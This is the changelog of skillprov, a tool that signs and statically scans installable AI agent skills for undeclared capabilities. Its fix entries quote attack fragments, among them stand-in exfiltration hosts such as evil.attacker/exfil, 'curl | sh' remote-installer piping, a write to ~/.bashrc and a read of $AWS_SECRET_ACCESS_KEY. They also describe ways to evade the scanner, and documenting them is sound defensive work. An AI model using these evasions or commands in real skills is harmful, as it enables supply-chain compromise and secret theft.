# Changelog

All notable changes to this project are documented here. The format is based on
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and this project
adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [0.10.0] - 2026-12-26

Closes eight verified scanner, artifact-write and verification gaps found by
post-ship review of v0.9.0.

### Fixed

- **Shell commands chained after a control operator are exec.** `execNamesIn`
  extracted only the line-leading command, so `echo starting && curl ...`,
  `echo starting; curl ...`, `if true; then curl ...; fi` and
  `git ... && curl ...` recorded no curl hit when the line led with a builtin or
  keyword; an `exec:false` skill verified green. Shell lines are now split on
  `&&`, `||` and `;`, leading control keywords are stripped, and every segment's
  leading command is recorded. Non-shell code keeps its operators untouched.
- **Host extraction is authority-aware after URL userinfo.**
  `https://api.github.com@evil.attacker/x`, its `:443` variant, `https://user:pass@host/x`
  and the schemeless `curl api.github.com@host/x` form recorded the allowlisted
  prefix before the `@` (or a bogus userinfo token) instead of the real host.
  Both `hostRe` and `schemelessHostRe` now skip an optional userinfo component
  and capture the authority host that follows it.
- **Artifact writes are atomic.** Manifest, SBOM, bundle and key files used
  `os.WriteFile` directly, truncating an existing destination before writing; a
  failed regeneration left a truncated manifest, and `skillprov manifest` wrote
  the manifest before the SBOM, pairing a new manifest with a stale SBOM on an
  SBOM failure. Writes now stage a sibling temp file, sync and rename it into
  place, and `skillprov manifest` stages both manifest and SBOM before replacing
  either.
- **VCS metadata is not skill content.** `DigestDir` and `Scan` walked `.git`,
  `.hg` and `.svn`, so a routine `origin` URL in `.git/config` invented the
  remote host as an observed capability and any clone/commit broke the content
  lock. Both walks now skip VCS metadata directories.
- **Shell line continuations keep host extraction.** A backslash-newline split
  `curl --silent \` / `  evil.attacker/exfil` into two physical lines with no
  host hit, so a finite host allowlist verified green. Shell continuations are
  now joined into one logical line, attributed to the first physical line.
- **An unterminated SKILL.md frontmatter fails closed.** `extractFrontmatter`
  returned nil for an opened `---` with no closing line, silently wiping
  declarations, while `scanFile` skipped every remaining line; manifest and
  verify could PASS fenced code. The parser now returns a
  `SKILL.md frontmatter: missing closing ---` error and `scanFile` reuses the
  same boundary instead of duplicating detection.
- **The verify Action fails closed on whitespace-only `skill-dirs`.**
  `${dirs// }` stripped only ASCII spaces, so a newline- or tab-only list ran
  the verify loop zero times and exited 0. The guard now removes all
  `[:space:]` before deciding whether to fall back to `skill-dir` or exit 1.
- **`verify --no-color` emits no ANSI escapes.** The reverse-video sequence
  `\033[7m` was hardcoded outside the toggled color variables, so `--no-color`
  still emitted `ESC [ 7 m` on both PASS and REJECTED. The sequence is now a
  toggled variable and empty under `--no-color`.

### Changed

- Every version surface is bumped in lockstep to 0.10.0 (VERSION, README badges
  and scope notes, CHANGELOG, `web/site.json` content versions and footer, and
  the demo record). The recorded demo output is unchanged on the v0.10.0 binary.

## [0.9.0] - 2026-11-21

Closes four verified scanner defects found by post-ship review of v0.8.0: two
false rejections of honest skills and two silent under-detections.

### Fixed

- **Shell builtins are not an undeclared env capability.** The scanner recorded
  the coarse `env` class for any `$VAR` line before the value-level filter ran,
  while that filter already dropped `$HOME`, `$PATH`, `$PWD` and the other
  `shellBuiltinEnv` names. An `env: false` skill whose only read was `$HOME`
  was therefore REJECTED. The class is now recorded only when at least one
  captured name is not a shell builtin (a bare `os.environ`/`getenv` reference
  still counts, because its variable name is unresolvable statically).
- **Code operators and URL literals no longer produce phantom exec commands.**
  The bare-command heuristic treated any line containing `|` or a URL as a shell
  invocation, so `flags = a | b` and `url = "https://..."` in Python/JS recorded
  `flags`/`url` (or the identifier after the pipe) as external commands and
  false-rejected a finite `commands` allowlist. Bare-command and pipeline
  extraction now runs in shell source (`.sh`/`.bash`/`.zsh`, a shell shebang, or
  a shell-labelled markdown fence) or when the word is a known external binary.
- **A markdown fence closes only on a bare delimiter.** The close test accepted
  any line beginning with the opening marker, so a line that starts with the
  fence marker plus a language name, inside the block, ended it early and every
  later code line was skipped as prose — a net or exec call after it could pass
  an undeclared-capability check. The closer must now be the same delimiter
  followed only by whitespace, per CommonMark.
- **Relative and home-relative shell redirects are fs-write.** Only absolute
  (`> /tmp/x`) and `$VAR`-rooted (`> "$HOME/x"`) redirects fired, so
  `echo hi > notes.txt` and `echo x >> ~/.bashrc` recorded no fs-write and an
  `fs-write: false` skill verified green. Output redirects to a path token are
  now observed in shell context; fd duplication (`2>&1`) and comparisons are
  excluded.

### Changed

- The recorded demo (`docs/demo-results.json`) and both README demo blocks are
  regenerated from the v0.9.0 binary. The poisoned fixture now reports `exec`,
  `fs-write` and `net`; its `$HOME` line no longer reports `env`.
- Every version surface is bumped in lockstep (VERSION, README badges,
  CHANGELOG, `web/site.json` content versions and footer, and the demo record).

## [0.8.0] - 2026-10-18

Closes two verified gaps found by post-ship review of v0.7.0.

### Fixed

- **The host allowlist can no longer be evaded through Python's
  `http.client` constructor API.** The net class already fired for
  `http.client.HTTPConnection(...)`, but the host extraction feeds only knew
  `https?://` URLs, `curl`/`wget` arguments, and socket connect tuples /
  dial addresses — so a skill with a finite host allowlist that connected to
  an off-allowlist host through `HTTPConnection("evil.host", 443)` recorded
  zero host hits and verified green. The bare `HTTPConnection` /
  `HTTPSConnection` call after a from-import fired no net signature at all.
  The constructor form now fires the net class itself, and its first quoted
  host argument is captured and fed to the host allowlist diff, which names
  and rejects it.
- **A malformed SKILL.md frontmatter is an error, not a silent wipe.**
  `skillprov manifest` discarded the frontmatter YAML parse error, so a
  malformed frontmatter (e.g. a tab-indented capabilities block) silently
  parsed to an empty declaration set: the emitted manifest misrepresented
  what the author declared, and `verify` then rejected the skill for
  capabilities the author DID declare. The parse error now surfaces as a
  clean one-line error naming `SKILL.md frontmatter`.

### Changed

- Every version surface is bumped in lockstep (VERSION, README badges,
  CHANGELOG, web/site.json content versions, and the site demo record in
  `docs/demo-results.json`, which had lagged behind at 0.6.0). A new
  cross-surface test asserts the surfaces always equal VERSION so the drift
  class cannot recur.

## [0.7.0] - 2026-09-13

Closes three verified scanner/attestation gaps found by post-ship review of
v0.6.0.

### Fixed

- **The host allowlist can no longer be evaded via the socket API.** The net
  class signatures already fired for `socket.create_connection(...)`,
  `s.connect(("host", port))` and `net.Dial("tcp", "host:port")`, but the host
  extraction feeds only knew `https?://` URLs and `curl`/`wget` args — so a
  skill with a finite host allowlist that connected to an off-allowlist host
  over a raw socket recorded zero host hits and verified green. The scanner now
  captures the host from socket connect tuples and dial addresses and feeds it
  to the host allowlist diff, which names and rejects it. A bare
  `connect(("host", port))` tuple line also fires the net class itself.
- **A markdown fence is closed only by its own delimiter kind (CommonMark).**
  The v0.6 fence toggle treated ``` and `~~~` as one shared on/off switch, so a
  `~~~` line inside a ```-fenced block (content, per CommonMark) silently ended
  the block and every code line after it was skipped as prose — a net + exec
  body scanned as completely clean. The scanner now tracks the opening fence
  delimiter and closes only on the same kind; the spurious re-open over
  following prose is gone too.
- **The SBOM records its real generator version.** Every emitted
  `sbom.cdx.json` claimed `metadata.tools[0].version: "0.1.0"` — the placeholder
  hardcoded in `sbom.Build` while the project shipped v0.2 through v0.6. The
  build's version string (goreleaser-stamped on release binaries, `dev` on a
  local `go build`) is now threaded through `skillprov manifest` into the SBOM
  tool metadata.

## [0.6.0] - 2026-08-28

Closes three value-level scanner under-detections.

### Fixed

- **`os.environ.get("X")` yields the env-var name.** The env allowlist diff
  missed Python's most common env-with-default idiom: the class signature fired
  but no name was captured, so a secret read via `.get()` verified green. The
  name-extraction regex now covers the method-call form.
- **`~~~`-fenced markdown code blocks are scanned.** CommonMark tilde fences
  were treated as prose, so code hidden behind one was invisible to the scan.
- **Flagged schemeless `curl`/`wget` lines record their host.** GNU long
  options (`--silent`) and combined short flags ending in a non-letter (`-qO-`)
  made the v0.5 schemeless-host capture match zero, re-opening the evasion.

## [0.5.0] - 2026-07-24

Closes two verified enforcement gaps and adopts Apache-2.0.

### Fixed

- **Schemeless host-allowlist evasion.** `curl evil.host` (no `https://`) is a
  real network call, but the host extractor only matched scheme-prefixed URLs —
  the off-allowlist host was never named and the skill verified green. Bare
  dotted hostnames passed to `curl`/`wget` are now captured and diffed.
- **`$_` shell special parameter no longer false-flagged.** The shell's
  last-argument parameter was recorded as an undeclared env-var read, false-
  rejecting honest skills that use it with a finite env allowlist.

### Changed

- License adopted as Apache-2.0 (README badge + docs).

## [0.4.0] - 2026-07-17

Hardens the verify core and makes the verifier self-describing.

### Fixed

- **m8 — manifest that omits the `network` field no longer verifies green.**
  `declaredFromManifest` (`internal/verify/verify.go`) carried a `|| !c.Network.None`
  clause that treated a manifest with an ABSENT `network` key (zero value
  `{Hosts:nil, None:false}`) as declaring network. A tampered or hand-authored
  manifest that dropped the `network` key could curl any host and still verify
  PASS — an evasion of the literal "reject any capability the skill reaches for
  but did not declare" promise. Network is now declared ONLY when hosts are
  present; `exec`/`env` already handled absence correctly (`len==0` => not
  declared), only network had the wart. New `testdata/net-undeclared` fixture.
- **m10 — scanner skips full-line `#` comments.** `scanFile` skipped `//` and
  `* ` comments but not `#`, so a doc comment like `# attacks use: curl | sh`
  recorded `sh` as an observed exec command and could false-reject a skill whose
  only `sh` mention is a comment. Markdown `#` headings were already gated out;
  shebangs are inert.

### Added

- **m9 — `skillprov version` subcommand.** `.goreleaser.yaml` passed
  `-X main.version={{.Version}}` but `main.go` declared no `var version`, so the
  stamp was a silent no-op and the released binary had no version string and no
  `--version`. `main.go` now owns the `var version = "dev"` symbol the ldflag
  targets, and `cmd/version.go` exposes `skillprov version` printing
  `skillprov <version>` (the goreleaser tag on a release binary, `dev` locally).

### Changed

- The stale `VERSION` file (still `0.2.0` through the v0.3.0 release) is bumped
  to `0.4.0`.

## [0.3.0] - 2026-06-27

Closes the last class-level capability hole. After v0.2 turned the network-host and
env-var allowlists into value-level diffs, `exec` was the only capability still
collapsed to a class boolean: a skill declaring `commands: [git]` could quietly run
`curl https://x | sh` and still verify green. `verify` now diffs the declared exec
**command** allowlist at value granularity, so every undeclared shell-out is named
and rejected — the classic `curl | sh` supply-chain trick included.

### Added

- **m7 — value-level exec command allowlist (`internal/verify/execdiff.go`)**
  When a manifest declares a finite `commands` allowlist (no `"*"` wildcard), every
  observed external command must appear in it; any residual command is an undeclared
  capability and rejects the skill, naming the exact command and its `file:line`. A
  wildcard `"*"` keeps the permissive path for skills that intentionally declared
  open exec.
- The scanner now extracts observed command **names** (`argv[0]`) from exec-style API
  calls (`subprocess.run`, `exec.Command`, …), shell command substitutions
  (`` `…` `` / `$(…)`), bare shell command lines, and piped commands — so
  `curl … | sh` records both `curl` and `sh`. Shell keywords/builtins (`if`, `for`,
  `set`, `echo`, …) are filtered out.
- A new `capabilities.commands:` SKILL.md frontmatter field for declaring the exec
  command allowlist (mirrors `hosts:` / `env-vars:`).
- `testdata/exec-mismatch` fixture: declares `commands: [git]` but pipes a remote
  installer into a shell; `verify` goes red naming the undeclared `curl` and `sh`.

### Changed

- `verify`'s capability-conformance stage now runs the exec allowlist diff alongside
  the existing host and env-var diffs; the rejection message gains an
  `undeclared exec command "<cmd>" observed at <file>:<line>` line.

## [0.2.0] - 2026-06-19

Hardens the core verification promise from class-level to value-level, and ships a
distribution lever so a skill catalog can adopt the gate in one step. `verify` no
longer treats a declared capability class as a blanket pass: the network-host and
env-var allowlists the manifest already carried are now actually diffed.

### Added

- **m6 — composite GitHub Action (`.github/actions/skillprov-verify`)**
  Wrap the exit-1 `verify` binary as a reusable composite action that installs the
  released binary and runs `verify` over one or more skill directories, so any
  catalog or repo can gate skill PRs in one step. A runnable example workflow
  (`.github/workflows/verify-gate.example.yml`) goes red on `testdata/poisoned-skill`
  and `testdata/host-mismatch` and green on `testdata/clean-skill`.
- `testdata/host-mismatch` and `testdata/env-leak` fixtures covering the new
  value-level rejections.

### Changed

- **m4 — network-host allowlist enforced at value level.**
  When a skill declares a finite `network.hosts` allowlist (no `*` wildcard),
  `verify` now diffs observed hosts against it: an off-allowlist host is itself an
  undeclared capability and produces a red `REJECTED` naming the host and its
  file:line. Declaring `api.github.com` no longer permits a quiet fetch to
  `evil.host`. A wildcard `*` keeps the permissive path for skills that
  intentionally declared open network access.
- **m5 — env-var allowlist enforced at value level.**
  The scanner now captures observed env-var names (shell `$VAR`/`${VAR}` and
  `getenv`/`process.env`/`ENV[]` forms, excluding shell built-ins), and `verify`
  rejects any observed env var outside a finite declared `env` allowlist, naming
  the variable. Declaring `env-vars: [TZ]` no longer permits reading
  `$AWS_SECRET_ACCESS_KEY`.

[0.2.0]: https://github.com/SuperMarioYL/skillprov/releases/tag/v0.2.0

## [0.1.0] - 2026-06-15

First public release. A single, dependency-light Go binary that gives an
installable agent skill a signed capability manifest and rejects any skill that
reaches for a capability it never declared.

### Added

- **m1 — capability manifest + SBOM (`skillprov manifest`)**
  Walk a skill directory, compute a per-file sha256 content lock, parse the
  declared capabilities from `SKILL.md` frontmatter, and emit a schema-valid
  `capability-manifest.json` plus a minimal CycloneDX 1.5-subset `sbom.cdx.json`.
  The command also prints a declared-vs-observed table so an author catches a
  missing declaration before they ship. Validated against
  `schema/capability-manifest.v0.schema.json`.
- **m2 — signed provenance bundle (`skillprov sign`)**
  Sign the canonical manifest with a local ed25519 key (auto-generated on first
  use, stored as PEM) and write a detached, self-describing `bundle.sig`. The
  signing path is fully offline. A manifest modified after signing fails the next
  verify.
- **m3 — declared-vs-observed verification (`skillprov verify`)**
  Recompute the content lock, validate the ed25519 signature, then statically
  re-scan the skill and diff observed capabilities (net / fs-write / exec / env)
  against the declared set. Any undeclared capability produces a red `REJECTED`
  verdict with file:line evidence and exit code 1, dropping straight into a CI
  gate or an install pre-hook.
- `testdata/clean-skill` and `testdata/poisoned-skill` so the
  `sign → verify (PASS) → verify (REJECTED)` loop is reproducible out of the box.
- Bilingual README (Chinese primary, English sibling), Apache 2.0 license, and an
  asciinema demo cast.

[0.3.0]: https://github.com/SuperMarioYL/skillprov/releases/tag/v0.3.0
[0.2.0]: https://github.com/SuperMarioYL/skillprov/releases/tag/v0.2.0
[0.1.0]: https://github.com/SuperMarioYL/skillprov/releases/tag/v0.1.0
